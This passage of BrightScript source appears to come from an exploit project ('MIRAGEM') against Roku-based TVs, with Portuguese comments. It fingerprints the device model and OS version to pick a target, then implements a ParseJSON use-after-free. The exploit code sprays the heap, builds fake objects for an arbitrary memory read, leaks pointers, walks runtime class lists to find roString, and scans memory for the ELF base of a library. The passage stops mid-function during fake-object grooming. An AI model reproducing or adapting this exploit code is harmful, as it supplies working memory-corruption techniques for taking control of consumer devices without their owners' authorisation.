    out = []
    if info = invalid or type(info) <> "roAssociativeArray" then return out
    appendModelTokens(out, modelTokenList(fieldStr(info, "modelName")))
    appendModelTokens(out, modelTokenList(fieldStr(info, "friendlyModelName")))
    appendModelTokens(out, modelTokenList(fieldStr(info, "modelDisplay")))
    return out
end function

function deviceModelTokens(info as Object) as Object
    out = []
    if info = invalid or type(info) <> "roAssociativeArray" then return out
    appendModelTokens(out, modelTokenList(fieldStr(info, "model")))
    appendModelTokens(out, modelTokenList(fieldStr(info, "hw")))
    appendModelTokens(out, deviceModelNumberTokens(info))
    appendModelTokens(out, deviceModelNameTokens(info))
    appendModelTokens(out, modelTokenList(fieldStr(info, "details")))
    return out
end function

function deviceModelText(info as Object) as String
    toks = deviceModelTokens(info)
    nums = deviceModelNumberTokens(info)
    names = deviceModelNameTokens(info)
    if toks.Count() = 0 then return "(vazio/generico)"
    out = ""
    for each t in toks
        if out <> "" then out = out + "/"
        out = out + t
    end for
    return out + " (number=" + modelListCsv(nums) + " name=" + modelListCsv(names) + ")"
end function

function tokenListsIntersect(a as Object, b as Object) as Boolean
    if a = invalid or b = invalid then return false
    for each x in a
        for each y in b
            if x = y then return true
        end for
    end for
    return false
end function

function targetModelCompatible(kt as Object, info as Object) as Boolean
    nums = targetModelNumbers(kt)
    names = targetModelNames(kt)
    if nums.Count() > 0 or names.Count() > 0 then
        ' alvo H536X exige par especifico: modelNumber + modelName (H000X sozinho NAO valida)
        if nums.Count() = 0 or names.Count() = 0 then return false
        dnums = deviceModelNumberTokens(info)
        dnames = deviceModelNameTokens(info)
        if dnums.Count() = 0 or dnames.Count() = 0 then return false
        return tokenListsIntersect(dnums, nums) and tokenListsIntersect(dnames, names)
    end if
    tids = targetModelTokens(kt)
    if tids.Count() = 0 then return false
    dids = deviceModelTokens(info)
    if dids.Count() = 0 then return false
    return tokenListsIntersect(dids, tids)
end function

function targetHasH536xModel(kt as Object) as Boolean
    nums = targetModelNumbers(kt)
    names = targetModelNames(kt)
    ids = targetModelTokens(kt)
    hws = targetHwModels(kt)
    for each lst in [ids, nums, names, hws]
        for each id in lst
            if id = "G000X" or id = "E450AC58R" then return false
        end for
    end for
    if not tokenListsIntersect(nums, ["H536X"]) then return false
    if not tokenListsIntersect(names, ["PTV24G5YR2CP"]) then return false
    if not tokenListsIntersect(ids, ["H536X"]) or not tokenListsIntersect(ids, ["PTV24G5YR2CP"]) then return false
    return true
end function

function deviceModelMatchesAny(info as Object, targets as Object) as Boolean
    if targets = invalid or targets.Count() = 0 then return false
    for each t in targets
        if targetModelCompatible(t, info) then return true
    end for
    return false
end function

function getDeviceInfo() as Object
    res = { model: "?", hw: "", modelName: "", modelNumber: "", modelDisplay: "", friendlyModelName: "", vendor: "", ecpHw: "", details: "", os: "?", build: "?", buildNumber: "", raw: "", ecp: false }
    di = CreateObject("roDeviceInfo")
    if di <> invalid then
        mstr = di.GetModel()
        if type(mstr) = "String" then res.model = mstr
        md = di.GetModelDisplayName()
        if type(md) = "String" then res.modelDisplay = md
        det = di.GetModelDetails()
        if type(det) = "roAssociativeArray" then
            dn = fieldStrCi(det, "modelnumber")
            if dn = "" then dn = fieldStrCi(det, "modelNumber")
            dmn = fieldStrCi(det, "modelname")
            dhw = fieldStrCi(det, "hardware")
            if dhw = "" then dhw = fieldStrCi(det, "hardwareid")
            if dhw = "" then dhw = fieldStrCi(det, "hw")
            dmod = fieldStrCi(det, "model")
            if dmod <> "" and (res.model = "?" or res.model = "") then res.model = dmod
            if dn <> "" and res.modelNumber = "" then res.modelNumber = dn
            if dmn <> "" and res.modelName = "" then res.modelName = dmn
            if dhw <> "" then res.hw = dhw
            res.details = "vendor=" + fieldStrCi(det, "vendorname") + ";family=" + fieldStrCi(det, "family") + ";model=" + dmod + ";modelNumber=" + dn + ";modelName=" + dmn + ";hw=" + dhw
        end if
        if res.hw = "" then res.hw = res.model
        osv = di.GetOSVersion()
        if type(osv) = "roAssociativeArray" then
            if osv.DoesExist("major") and osv.DoesExist("minor") and osv.DoesExist("revision") then
                maj = "" + osv["major"]
                mnr = "" + osv["minor"]
                rev = "" + osv["revision"]
                bld = ""
                if osv.DoesExist("build") then bld = "" + osv["build"]
                res.os = maj + "." + mnr + "." + rev
                res.build = bld
            end if
        else if type(osv) = "String" then
            res.os = osv
        end if
        if res.os = "?" or res.os = "0.0.0" or res.os = ".." then
            ver = di.GetVersion()
            if type(ver) = "String" then res.raw = "GetVersion=" + ver
        end if
    end if
    e = m.installer.ecpInfo
    if e <> invalid then
        res.ecp = true
        sv = getStr(e, "software-version")
        sb = getStr(e, "software-build")
        bn = getStr(e, "build-number")
        mn = getStr(e, "model-number")
        mname = getStr(e, "model-name")
        fmname = getStr(e, "friendly-model-name")
        vname = getStr(e, "vendor-name")
        ehw = getStr(e, "hardware")
        if ehw = "" then ehw = getStr(e, "hardware-id")
        if ehw = "" then ehw = getStr(e, "hw-id")
        if sv <> "" then res.os = sv
        if sb <> "" then res.build = sb
        if bn <> "" then res.buildNumber = bn
        if mn <> "" then res.modelNumber = mn
        if mname <> "" then res.modelName = mname
        if fmname <> "" then res.friendlyModelName = fmname
        if vname <> "" then res.vendor = vname
        if ehw <> "" then res.ecpHw = ehw
        if res.hw = "" then res.hw = res.model
        if res.raw <> "" then res.raw = res.raw + " "
        res.raw = res.raw + "ECP=" + sv + "/" + sb + "/" + bn
    end if
    if res.hw = "" then res.hw = res.model
    print "MIRAGEM: devinfo raw model="; res.model; " hw="; res.hw; " ecpHw="; res.ecpHw; " modelNumber="; res.modelNumber; " modelName="; res.modelName; " friendlyModelName="; res.friendlyModelName; " modelDisplay="; res.modelDisplay; " vendor="; res.vendor; " os="; res.os; " build="; res.build; " buildNumber="; res.buildNumber; " ecp="; res.ecp; " tokens="; deviceModelText(res); " "; res.raw
    return res
end function

function hexDigitValue(c as String) as Integer
    if c >= "0" and c <= "9" then return Asc(c) - 48
    if c >= "a" and c <= "f" then return Asc(c) - 87
    if c >= "A" and c <= "F" then return Asc(c) - 55
    return 0
end function

function hexByteAt(txt as String, idx as Integer) as Integer
    c1 = Mid(txt, idx, 1)
    c2 = Mid(txt, idx + 1, 1)
    d1 = 0
    if c1 >= "0" and c1 <= "9" then
        d1 = Asc(c1) - 48
    else if c1 >= "a" and c1 <= "f" then
        d1 = Asc(c1) - 87
    else if c1 >= "A" and c1 <= "F" then
        d1 = Asc(c1) - 55
    end if
    d2 = 0
    if c2 >= "0" and c2 <= "9" then
        d2 = Asc(c2) - 48
    else if c2 >= "a" and c2 <= "f" then
        d2 = Asc(c2) - 87
    else if c2 >= "A" and c2 <= "F" then
        d2 = Asc(c2) - 55
    end if
    return d1 * 16 + d2
end function

function addrBytes(s as String) as Object
    t = TrimStr("" + s)
    if Left(t, 2) = "0x" or Left(t, 2) = "0X" then t = Mid(t, 3)
    while Len(t) < 8
        t = "0" + t
    end while
    if Len(t) > 8 then t = Right(t, 8)
    b = []
    b.Push(hexByteAt(t, 7))
    b.Push(hexByteAt(t, 5))
    b.Push(hexByteAt(t, 3))
    b.Push(hexByteAt(t, 1))
    return b
end function

function hexHigh3(s as String) as LongInteger
    b = addrBytes(s)
    return b[1] + b[2] * 256 + b[3] * 65536
end function

function high3ToHex(h as LongInteger) as String
    x = h
    if x < 0 then x = x + 16777216.0
    s = ""
    digits = "0123456789abcdef"
    for i = 0 to 5
        d = x - Int(x / 16.0) * 16.0
        s = Mid(digits, Int(d) + 1, 1) + s
        x = Int(x / 16.0)
    end for
    return s
end function

function targetClassHigh3(t as Object) as LongInteger
    if t = invalid or type(t) <> "roAssociativeArray" then return -1
    if not t.DoesExist("libbrightscript") then return -1
    lb = t["libbrightscript"]
    if lb = invalid or type(lb) <> "roAssociativeArray" then return -1
    cls = getStr(lb, "ro_string_class")
    if cls = "" then return -1
    return hexHigh3(cls)
end function

function candidatesText(a as Object) as String
    if a = invalid or a.Count() = 0 then return "(nenhum)"
    s = ""
    for each h in a
        if s <> "" then s = s + ","
        s = s + "0x" + high3ToHex(h)
    end for
    return s
end function

function addCandidate(arr as Object, h as LongInteger) as Integer
    if h <= 0 or h > &hffffff then return 0
    b1 = h and 255
    b2 = (h >> 8) and 255
    b3 = (h >> 16) and 255
    if b1 = 0 or b2 = 0 or b3 = 0 then return 0
    for each x in arr
        if x = h then return 0
    end for
    if arr.Count() < 24 then arr.Push(h)
    return 1
end function


' ---------------------------------------------------------------- descoberta dinamica ParseJSON UAF (sem tabela)
function dynHexNib(n as Integer) as String
    digits = "0123456789abcdef"
    return Mid(digits, n + 1, 1)
end function
function dynHex2(b as Integer) as String
    if b < 0 then b = b + 256
    return dynHexNib(Int(b / 16)) + dynHexNib(b and 15)
end function
function dynHexByteAsciiHex(b as Integer) as String
    digits = "0123456789abcdef"
    c = Mid(digits, Int(b / 16) + 1, 1)
    d = Mid(digits, (b and 15) + 1, 1)
    return dynHex2(Asc(c)) + dynHex2(Asc(d))
end function
function dynHex32Raw(x as LongInteger) as String
    v = x
    s = ""
    for i = 0 to 3
        s = s + dynHex2(v and 255)
        v = v >> 8
    end for
    return s
end function
function dynJsonEscHexByte(b as Integer) as String
    if b = 0 then return ""
    if b = 34 or b = 92 then return "5c" + dynHex2(b)
    if b < 32 or b = 127 then return "5c753030" + dynHexByteAsciiHex(b)
    return dynHex2(b)
end function
function dynJsonEscHex32(x as LongInteger) as String
    v = x
    s = ""
    for i = 0 to 3
        b = v and 255
        s = s + dynJsonEscHexByte(b)
        v = v >> 8
    end for
    return s
end function
function dynUniq8(k as Integer) as String
    return "u" + Right("0000000" + Str(k).Trim(), 7)
end function
function dynPtrHex(p as LongInteger) as String
    v = p
    b0 = v and 255
    v = v >> 8
    b1 = v and 255
    v = v >> 8
    b2 = v and 255
    v = v >> 8
    b3 = v and 255
    return dynHex2(b3) + dynHex2(b2) + dynHex2(b1) + dynHex2(b0)
end function
function dynU32(x as LongInteger) as LongInteger
    if x < 0 then return x + 4294967296.0
    return x
end function
function dynPtrHasZero(p as LongInteger) as Boolean
    v = p
    for i = 0 to 3
        if (v and 255) = 0 then return true
        v = v >> 8
    end for
    return false
end function
function dynAlignLabel(addr as LongInteger) as String
    if addr = 0 then return "zero"
    if (addr and &hfff) = 0 then return "4K"
    if (addr and 255) = 0 then return "256B"
    return "unaligned"
end function
sub dynNote(st as Object, msg as String)
    if st = invalid then return
    if st["dynDiag"] = invalid then st["dynDiag"] = []
    if st["dynDiag"].Count() < 24 then st["dynDiag"].Push(msg)
    print "MIRAGEM: dyn diag "; msg
end sub
sub dynFailSummary(st as Object, msg as String)
    if st <> invalid then st["summary"] = msg
    dynNote(st, msg)
    if m <> invalid and m.installer <> invalid then m.installer.discSummary = msg
end sub
function dynWalkSummary(st as Object) as String
    w = invalid
    if st <> invalid then w = st["dynWalk"]
    if w = invalid or type(w) <> "roAssociativeArray" then return "sem dados da caminhada"
    rec = 0
    raw12 = 0
    pageEdge = 0
    if w.hdrRec <> invalid then rec = w.hdrRec
    if w.hdrRaw12 <> invalid then raw12 = w.hdrRaw12
    if w.hdrPage <> invalid then pageEdge = w.hdrPage
    return "steps=" + Str(w.steps).Trim() + " lastNext=0x" + dynPtrHex(w.lastNext) + " lastName=0x" + dynPtrHex(w.lastName) + " exit=" + w.exit + " hdrMax=" + Str(w.maxHeaderLen).Trim() + " hdrCurto=" + Str(w.shortHeaders).Trim() + " hdrVazio=" + Str(w.emptyHeaders).Trim() + " hdrRaw12=" + Str(raw12).Trim() + " hdrRec=" + Str(rec).Trim() + " hdrPage=" + Str(pageEdge).Trim()
end function
function dynLibScanSummary(st as Object) as String
    s = invalid
    if st <> invalid then s = st["dynLibScan"]
    if s = invalid or type(s) <> "roAssociativeArray" then return "sem dados do scan ELF"
    return "checked=" + Str(s.checked).Trim() + " ok4=" + Str(s.ok).Trim() + " curtos=" + Str(s.short).Trim() + " vazios=" + Str(s.empty).Trim() + " exit=" + s.exit
end function
function dynChooseBufBase(addr as LongInteger, marginStart as LongInteger) as LongInteger
    mrg = marginStart
    w = addr - mrg
    mrg = mrg + (w and 3)
    for t = 0 to 4096
        w = addr - mrg
        if w > 65536 and not dynPtrHasZero(w) then return w
        mrg = mrg + 16
    end for
    return 0
end function
function dynLeak(st as Object) as LongInteger
    raw = ReadAsciiFile("pkg:/discovery_class.json")
    if raw = invalid or raw = "" then return 0
    hold = []
    pad = "PPPPPPPPPPPPPPPPPPPPPPPPPPPPPP"
    for i = 0 to 4095
        tag = "H" + Right("0000" + Str(i).Trim(), 4)
        hold.Push(Left(pad, 30 - Len(tag)) + tag)
    end for
    drain = []
    for i = 1 to 512
        da = CreateObject("roByteArray")
        da.FromAsciiString("12345678"): drain.Push(da)
        db = CreateObject("roByteArray")
        db.FromAsciiString("1234567890123"): drain.Push(db)
        dc = CreateObject("roByteArray")
        dc.FromAsciiString("123456789012345678901234567890"): drain.Push(dc)
    end for
    j = ParseJSON(raw)
    if j = invalid then return 0
    xs = []
    for i = 1 to 64
        xs.Push(CreateObject("roByteArray"))
    end for
    j["d0"] = 1
    best = 0
    for i = 0 to xs.Count() - 1
        xs[i].FromHexString("31323334353637385a")
        v = xs[i].GetSignedLong(2)
        if v < 0 then v = v + 4294967296.0
        if (v and 255) = 90 then
            h = v >> 8
            if h >= &h10000 and h <= &hffffff then
                b1 = h and 255
                b2 = (h >> 8) and 255
                b3 = (h >> 16) and 255
                if b1 <> 0 and b2 <> 0 and b3 <> 0 and h <> &h505050 then
                    best = v
                    exit for
                end if
            end if
        end if
    end for
    st["leakHold"] = hold
    st["leakDrain"] = drain
    st["leakJ"] = j
    st["leakX"] = xs
    if st["leakRefs"] = invalid then st["leakRefs"] = []
    st["leakRefs"].Push({ hold: hold, drain: drain, j: j, xs: xs })
    return best
end function
sub dynPrepTemplate(st as Object)
    if st["pre"] <> invalid then return
    tpl = ReadAsciiFile("pkg:/discovery_split.json").Trim()
    km = "########"
    kp = Instr(1, tpl, km)
    st["pre"] = Left(tpl, kp - 1)
    st["suf"] = Mid(tpl, kp + 8)
    st["seq"] = 0
    st["keep"] = []
    st["spray"] = []
end sub
sub dynSetupReader(st as Object, domain as LongInteger, addr as LongInteger)
    dynPrepTemplate(st)
    st["readerOk"] = false
    st["seq"] = st["seq"] + 1
    src = st["pre"] + dynUniq8(st["seq"]) + st["suf"]
    rdataHex = "41414141" + dynHex32Raw(domain) + dynHex32Raw(addr) + "41414141"
    ys = []
    for i = 1 to 64
        ys.Push(CreateObject("roByteArray"))
    end for
    hold = []
    pad = "PPPPPPPPPPPPPPPPPPPPPPPPPPPPPP"
    for i = 0 to 4095
        tag = "H" + Right("0000" + Str(i).Trim(), 4)
        hold.Push(Left(pad, 30 - Len(tag)) + tag)
    end for
    drain = []
    for i = 1 to 512
        da = CreateObject("roByteArray")
        da.FromAsciiString("12345678"): drain.Push(da)
        db = CreateObject("roByteArray")
        db.FromAsciiString("1234567890123"): drain.Push(db)
        dc = CreateObject("roByteArray")
        dc.FromAsciiString("123456789012345678901234567890"): drain.Push(dc)
    end for
    if st["setupRefs"] = invalid then st["setupRefs"] = []
    st["setupRefs"].Push({ hold: hold, drain: drain })
    j = ParseJSON(src)
    if j = invalid then
        st["rJ"] = invalid
        st["rYs"] = invalid
        st["out"] = invalid
        return
    end if
    for i = 0 to ys.Count() - 1
        ys[i].FromHexString(rdataHex)
    end for
    st["keep"].Push(j)
    st["spray"].Push(ys)
    st["rJ"] = j
    st["rYs"] = ys
    out = CreateObject("roByteArray")
    out.FromAsciiString("PPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPPP")
    st["out"] = out
    st["readerOk"] = true
end sub
function dynFakeRead(st as Object, domain as LongInteger, addr as LongInteger) as Object
    rdataHex = "41414141" + dynHex32Raw(domain) + dynHex32Raw(addr) + "41414141"
    rys = st["rYs"]
    if rys = invalid then
        st["dynReadUnavailable"] = true
        return CreateObject("roByteArray")
    end if
    for i = 0 to rys.Count() - 1
        rys[i].FromHexString(rdataHex)
    end for
    rj = st["rJ"]
    if rj = invalid then
        st["dynReadUnavailable"] = true
        return CreateObject("roByteArray")
    end if
    v = rj["a"]
    out = st["out"]
    if out = invalid then
        out = CreateObject("roByteArray")
        st["out"] = out
    end if
    if v = invalid or (type(v) <> "String" and type(v) <> "roString") then
        st["dynReadInvalid"] = true
        return CreateObject("roByteArray")
    end if
    r = out.FromAsciiString(v)
    return out
end function
sub dynCleanupReader(st as Object)
    j = st["rJ"]
    if j <> invalid then j["d0"] = 1
    st["spray"] = invalid
    st["keep"] = invalid
    st["rJ"] = invalid
    st["rYs"] = invalid
    st["out"] = invalid
end sub
' O reader fake devolve uma string NUL-terminada: um 0x00 no meio de um
' header/palavra trunca a leitura contigua. Reconstroi ate maxLen bytes
' relendo a partir de cada posicao ja coberta (endereco-relativo), sem
' cruzar o limite da pagina 4K. Se a leitura original ja tem maxLen bytes,
' e copiada sem leituras extras (caminho 15.0.4/15.3.4 inalterado).
' Hipotese (docs/PARSEJSON-UAF.md §5): leitura vazia no proximo endereco e
' tratada como 0x00; se o byte real nao for nulo (limite/erro), a releitura
' devolve os bytes reais e nenhum NUL e inventado.
function dynGrowBytes(st as Object, domain as LongInteger, addr as LongInteger, maxLen as Integer, b as Object) as Object
    if b = invalid then return invalid
    empty = CreateObject("roByteArray")
    if maxLen <= 0 then return empty
    if st["dynReadInvalid"] = true or st["dynReadUnavailable"] = true then return invalid
    raw = b.Count()
    if raw >= maxLen then
        hx = ""
        for i = 0 to maxLen - 1
            v = b[i]
            if v < 0 then v = v + 256
            hx = hx + dynHex2(v)
        end for
        out = CreateObject("roByteArray")
        out.FromHexString(hx)
        return out
    end if
    pageEnd = (Int(addr / 4096) + 1) * 4096
    pageRemain = pageEnd - addr
    limit = maxLen
    if pageRemain < limit then limit = pageRemain
    if limit <= 0 then return empty
    hx = ""
    take = raw
    if take > limit then take = limit
    for i = 0 to take - 1
        v = b[i]
        if v < 0 then v = v + 256
        hx = hx + dynHex2(v)
    end for
    n = take
    pos = take
    while n < limit and pos < limit
        if addr + pos >= pageEnd then exit while
        c = dynFakeRead(st, domain, addr + pos)
        if st["dynReadInvalid"] = true or st["dynReadUnavailable"] = true then return invalid
        m = 0
        if c <> invalid then m = c.Count()
        if m <= 0 then
            hx = hx + "00"
            n = n + 1
            pos = pos + 1
        else
            rem = limit - n
            t = m
            if t > rem then t = rem
            for i = 0 to t - 1
                v = c[i]
                if v < 0 then v = v + 256
                hx = hx + dynHex2(v)
            end for
            n = n + t
            pos = pos + t
        end if
    end while
    out = CreateObject("roByteArray")
    if n > 0 then out.FromHexString(hx)
    return out
end function
function dynReadBytesAt(st as Object, domain as LongInteger, addr as LongInteger, maxLen as Integer) as Object
    b = dynFakeRead(st, domain, addr)
    return dynGrowBytes(st, domain, addr, maxLen, b)
end function
function dynReadHeaderBytes(st as Object, domain as LongInteger, cls as LongInteger) as Object
    if st["dynHdrRaw12"] = invalid then st["dynHdrRaw12"] = 0
    if st["dynHdrShortRaw"] = invalid then st["dynHdrShortRaw"] = 0
    if st["dynHdrRecovered"] = invalid then st["dynHdrRecovered"] = 0
    if st["dynHdrPageEdge"] = invalid then st["dynHdrPageEdge"] = 0
    b = dynFakeRead(st, domain, cls)
    rawN = 0
    if b <> invalid then rawN = b.Count()
    if rawN >= 12 then
        st["dynHdrRaw12"] = st["dynHdrRaw12"] + 1
    else
        st["dynHdrShortRaw"] = st["dynHdrShortRaw"] + 1
    end if
    out = dynGrowBytes(st, domain, cls, 12, b)
    if out = invalid then return invalid
    if rawN < 12 then
        if out.Count() >= 12 then
            st["dynHdrRecovered"] = st["dynHdrRecovered"] + 1
            if st["dynHdrRecovered"] <= 4 then
                dynNote(st, "hdr rec 0x" + dynPtrHex(cls) + " raw=" + Str(rawN).Trim() + "B -> " + Str(out.Count()).Trim() + "B hex=" + Left(out.ToHexString(), 24))
            end if
        else
            st["dynHdrPageEdge"] = st["dynHdrPageEdge"] + 1
        end if
    end if
    return out
end function
function dynWordHexFromBa(ba as Object, off as Integer) as String
    if ba = invalid or off < 0 or ba.Count() < off + 4 then return "????????"
    b0 = ba[off]
    b1 = ba[off + 1]
    b2 = ba[off + 2]
    b3 = ba[off + 3]
    if b0 < 0 then b0 = b0 + 256
    if b1 < 0 then b1 = b1 + 256
    if b2 < 0 then b2 = b2 + 256
    if b3 < 0 then b3 = b3 + 256
    return dynHex2(b3) + dynHex2(b2) + dynHex2(b1) + dynHex2(b0)
end function
function dynAsciiPreview(ba as Object, maxChars as Integer) as String
    if ba = invalid or maxChars <= 0 then return ""
    s2 = ""
    for i = 0 to ba.Count() - 1
        if Len(s2) >= maxChars then exit for
        v = ba[i]
        if v < 0 then v = v + 256
        if v >= 32 and v < 127 then
            s2 = s2 + Chr(v)
        else
            s2 = s2 + "."
        end if
    end for
    return s2
end function
sub dynProbeClassLayout(st as Object, domain as LongInteger, found as LongInteger, page as LongInteger)
    h = dynReadBytesAt(st, domain, found, 12)
    if h = invalid or h.Count() < 12 then
        cnt = 0
        if h <> invalid then cnt = h.Count()
        dynNote(st, "layout roString=0x" + dynPtrHex(found) + " header incompleto (" + Str(cnt).Trim() + "B)")
        return
    end if
    page4k = Int(page / 4096) * 4096
    offF = found and &hfff
    ' palavra anterior ao registro (teste de ponteiro previous), so na mesma pagina 4K
    prevS = "page_edge"
    if offF >= 4 then
        prevS = "invalid"
        pw = dynReadBytesAt(st, domain, found - 4, 4)
        if pw <> invalid then
            if pw.Count() >= 4 then
                prevS = "0x" + dynWordHexFromBa(pw, 0)
            else
                prevS = "short(" + Str(pw.Count()).Trim() + "B)"
            end if
        end if
    end if
    if st["dynReadInvalid"] = true or st["dynReadUnavailable"] = true then return
    ' leitura crua em found/found+1/found+4: mostra truncamento por NUL e se e endereco-relativa
    r = dynFakeRead(st, domain, found)
    if st["dynReadInvalid"] = true or st["dynReadUnavailable"] = true then return
    raw0 = Left(r.ToHexString(), 24)
    raw1 = "page_edge"
    if offF <= &hffe then
        r = dynFakeRead(st, domain, found + 1)
        if st["dynReadInvalid"] = true or st["dynReadUnavailable"] = true then return
        raw1 = Left(r.ToHexString(), 24)
    end if
    raw4 = "page_edge"
    if offF <= &hffb then
        r = dynFakeRead(st, domain, found + 4)
        if st["dynReadInvalid"] = true or st["dynReadUnavailable"] = true then return
        raw4 = Left(r.ToHexString(), 24)
    end if
    ' nome em +8 (little-endian): confirma roString; big-endian so le se cair na mesma pagina 4K conhecida
    namep = dynU32(h.GetSignedLong(2))
    nameS = ""
    region = page and &hfff00000
    if namep > 4096 and namep >= region and namep < region + 1048576 then
        rn = dynFakeRead(st, domain, namep)
        if st["dynReadInvalid"] = true or st["dynReadUnavailable"] = true then return
        if rn <> invalid and rn.Count() > 0 then nameS = dynAsciiPreview(rn, 24)
    end if
    b0 = h[8]
    b1 = h[9]
    b2 = h[10]
    b3 = h[11]
    if b0 < 0 then b0 = b0 + 256
    if b1 < 0 then b1 = b1 + 256
    if b2 < 0 then b2 = b2 + 256
    if b3 < 0 then b3 = b3 + 256
    beHex = dynHex2(b0) + dynHex2(b1) + dynHex2(b2) + dynHex2(b3)
    beVal = b0 * 16777216.0 + b1 * 65536.0 + b2 * 256.0 + b3
    beNote = "be_fora_4k(leitura ignorada)"
    if beVal >= page4k and beVal < page4k + 4096 then
        rb = dynReadBytesAt(st, domain, Int(beVal), 16)
        if rb = invalid then
            beNote = "be_invalid"
        else if rb.Count() > 0 then
            beNote = "be='" + dynAsciiPreview(rb, 16) + "'"
        else
            beNote = "be_vazio"
        end if
    end if
    dynNote(st, "layout roString=0x" + dynPtrHex(found) + " w0=0x" + dynWordHexFromBa(h, 0) + " w1=0x" + dynWordHexFromBa(h, 4) + " w2=0x" + dynWordHexFromBa(h, 8) + " prev-4=" + prevS + " name='" + nameS + "' be=0x" + beHex + " " + beNote)
    dynNote(st, "reader roString=0x" + dynPtrHex(found) + " raw0=" + raw0 + " +1=" + raw1 + " +4=" + raw4)
end sub
function dynFindClassByName(st as Object, domain as LongInteger, page as LongInteger, wantHex as String, startCls as LongInteger) as LongInteger
    cls = startCls
    seen = 0
    visited = []
    exitWhy = "not_found"
    lastNext = 0
    lastName = 0
    shortHeaders = 0
    emptyHeaders = 0
    shortNames = 0
    emptyNames = 0
    maxHeaderLen = 0
    wantLen = Int(Len(wantHex) / 2)
    region = page and &hfff00000
    while cls > 4096 and seen < 64
        dup = false
        for each oldCls in visited
            if oldCls = cls then dup = true
        end for
        if dup then
            exitWhy = "cycle"
            exit while
        end if
        visited.Push(cls)
        seen = seen + 1
        b = dynReadHeaderBytes(st, domain, cls)
        if b = invalid then
            exitWhy = "reader_invalid"
            exit while
        end if
        bh = b.Count()
        if bh > maxHeaderLen then maxHeaderLen = bh
        if bh < 12 then
            if bh <= 0 then
                emptyHeaders = emptyHeaders + 1
                exitWhy = "header_empty"
            else
                shortHeaders = shortHeaders + 1
                exitWhy = "short_header(" + Str(bh).Trim() + "B<NUL?)"
            end if
            exit while
        end if
        nxt = dynU32(b.GetSignedLong(1))
        namep = dynU32(b.GetSignedLong(2))
        lastNext = nxt
        lastName = namep
        if namep <= 4096 then
            exitWhy = "name_ptr_invalid"
            exit while
        end if
        if namep < region or namep >= region + 1048576 then
            exitWhy = "name_out_of_region"
            exit while
        end if
        ' Nome ASCII (roString/roByteArray) nao contem NUL: leitura curta aqui e
        ' ponteiro errado/nome diferente, entao nao reconstroi nem inventa zero.
        nb = dynFakeRead(st, domain, namep)
        nh = nb.Count()
        if nh > 0 then
            if nb.ToHexString() = wantHex then
                return cls
            end if
            if nh < wantLen then shortNames = shortNames + 1
        else
            emptyNames = emptyNames + 1
        end if
        ' next e validado depois do nome: no 16.0.4 o header reconstruido pode
        ' ter next=0/truncado com namep valido; se o nome bate, a classe e esta.
        if nxt = cls then
            exitWhy = "self_loop"
            exit while
        end if
        if nxt <= 4096 then
            exitWhy = "next_invalid"
            exit while
        end if
        if nxt < region or nxt >= region + 1048576 then
            exitWhy = "next_out_of_region"
            exit while
        end if
        cls = nxt
    end while
    if exitWhy = "not_found" and seen >= 64 then exitWhy = "step_limit"
    hdrRaw12 = 0
    hdrRec = 0
    hdrPageEdge = 0
    if st["dynHdrRaw12"] <> invalid then hdrRaw12 = st["dynHdrRaw12"]
    if st["dynHdrRecovered"] <> invalid then hdrRec = st["dynHdrRecovered"]
    if st["dynHdrPageEdge"] <> invalid then hdrPageEdge = st["dynHdrPageEdge"]
    st["dynWalk"] = { start: startCls, found: 0, steps: seen, lastCls: cls, lastNext: lastNext, lastName: lastName, exit: exitWhy, maxHeaderLen: maxHeaderLen, shortHeaders: shortHeaders, emptyHeaders: emptyHeaders, shortNames: shortNames, emptyNames: emptyNames, hdrRaw12: hdrRaw12, hdrRec: hdrRec, hdrPage: hdrPageEdge }
    dynNote(st, "walk " + wantHex + " start=0x" + dynPtrHex(startCls) + " steps=" + Str(seen).Trim() + " lastNext=0x" + dynPtrHex(lastNext) + " lastName=0x" + dynPtrHex(lastName) + " exit=" + exitWhy + " hdrMax=" + Str(maxHeaderLen).Trim() + " hdrCurto=" + Str(shortHeaders).Trim() + " hdrVazio=" + Str(emptyHeaders).Trim() + " hdrRaw12=" + Str(hdrRaw12).Trim() + " hdrRec=" + Str(hdrRec).Trim() + " hdrPage=" + Str(hdrPageEdge).Trim() + " namesCurto=" + Str(shortNames).Trim() + " namesVazio=" + Str(emptyNames).Trim())
    return 0
end function
function dynFindLibBaseByReader(st as Object, domain as LongInteger, ptr as LongInteger) as LongInteger
    page = Int(ptr / 4096) * 4096
    checked = 0
    okReads = 0
    shortReads = 0
    emptyReads = 0
    emptyStreak = 0
    exitWhy = "not_found"
    for i = 0 to 1024
        if page < 4096 then
            exitWhy = "below_min"
            exit for
        end if
        checked = checked + 1
        b = dynFakeRead(st, domain, page)
        cnt = b.Count()
        if cnt >= 4 then
            okReads = okReads + 1
            emptyStreak = 0
            hx = b.ToHexString()
            if Left(hx, 8) = "7F454C46" then return page
        else if cnt > 0 then
            shortReads = shortReads + 1
            emptyStreak = emptyStreak + 1
        else
            emptyReads = emptyReads + 1
            emptyStreak = emptyStreak + 1
        end if
        if emptyStreak >= 128 then
            exitWhy = "empty_streak_128"
            exit for
        end if
        page = page - 4096
    end for
    if exitWhy = "not_found" then exitWhy = "page_limit"
    st["dynLibScan"] = { start: ptr, found: 0, checked: checked, ok: okReads, short: shortReads, empty: emptyReads, exit: exitWhy }
    dynNote(st, "libscan start=0x" + dynPtrHex(ptr) + " falhou checked=" + Str(checked).Trim() + " ok4=" + Str(okReads).Trim() + " curtos=" + Str(shortReads).Trim() + " vazios=" + Str(emptyReads).Trim() + " exit=" + exitWhy)
    return 0
end function
function dynFullFakeGroom(st as Object, tplFile as String, keyLetter as String, robaClass as LongInteger, page as LongInteger, bufBase as LongInteger) as Object
    domain = page + 1
    listNext = page + &h30
    listPrev = page + &h34
    badPtrs = ""
    if dynPtrHasZero(robaClass) then badPtrs = badPtrs + " robaClass"
    if dynPtrHasZero(domain) then badPtrs = badPtrs + " domain"
    if dynPtrHasZero(listNext) then badPtrs = badPtrs + " listNext"
    if dynPtrHasZero(listPrev) then badPtrs = badPtrs + " listPrev"
    if dynPtrHasZero(bufBase) then badPtrs = badPtrs + " bufBase"
    if badPtrs <> "" then
        print "MIRAGEM: dyn fake ptr contem byte zero; abortando:"; badPtrs
        dynNote(st, "fake groom recusado: ponteiro com byte zero (" + badPtrs + ") pageAlign=" + dynAlignLabel(page))
        return invalid
    end if
